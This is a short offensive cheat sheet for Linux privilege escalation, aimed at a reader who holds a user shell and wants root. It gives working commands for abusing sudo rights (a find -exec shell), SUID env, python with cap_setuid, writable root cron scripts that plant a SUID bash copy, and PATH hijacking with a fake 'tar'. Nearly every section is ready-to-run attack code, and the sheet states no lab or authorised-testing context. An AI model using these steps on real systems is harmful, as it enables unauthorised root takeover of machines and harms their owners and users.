# The Linux privilege-escalation checklist

You have a user shell. Now become root. Run these first, top to bottom.

## Quick wins
```
id ; sudo -l                               # what can I run as root?
find / -perm -4000 -type f 2>/dev/null     # SUID binaries
getcap -r / 2>/dev/null                    # file capabilities
cat /etc/crontab ; ls -la /etc/cron.d      # scheduled jobs (often run as root)
```

## 1. sudo rights
`sudo -l` lists commands you may run as another user. Almost any such command can be abused to spawn a root shell — check **GTFOBins** (https://gtfobins.github.io/). Example with `find`:

```
sudo find . -exec /bin/sh \; -quit
```

## 2. SUID binaries
A binary with the SUID bit runs as its **owner** (often root). If that binary runs another program by name, or has a known GTFOBins entry, you win. Example — a SUID `env`:

```
env /bin/sh -p        # -p stops the shell dropping privileges
```

## 3. Linux capabilities
Capabilities grant slices of root power to a single binary. `cap_setuid` on an interpreter is game over:

```
/path/python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'
```

## 4. Writable cron jobs / scripts run by root
If root runs a script on a timer and **you can edit that script** (you own it, or you are in its group, or it is world-writable), put your commands in it and wait:

```
echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' >> /path/to/job.sh
# after it runs:
/tmp/rootbash -p
```

## 5. PATH hijacking
If a root program calls another command **without a full path** (e.g. `system("tar ...")`), it searches `$PATH`. Drop a malicious `tar` early in `PATH`:

```
cd /tmp
printf '#!/bin/sh\ncp /bin/bash /tmp/rb; chmod +s /tmp/rb\n' > tar
chmod +x tar
PATH=/tmp:$PATH /usr/local/bin/vulnerable-suid-binary
/tmp/rb -p
```

## When stuck
Run `linpeas.sh` for an automated sweep, but understand each finding — the checklist above is what it is checking.
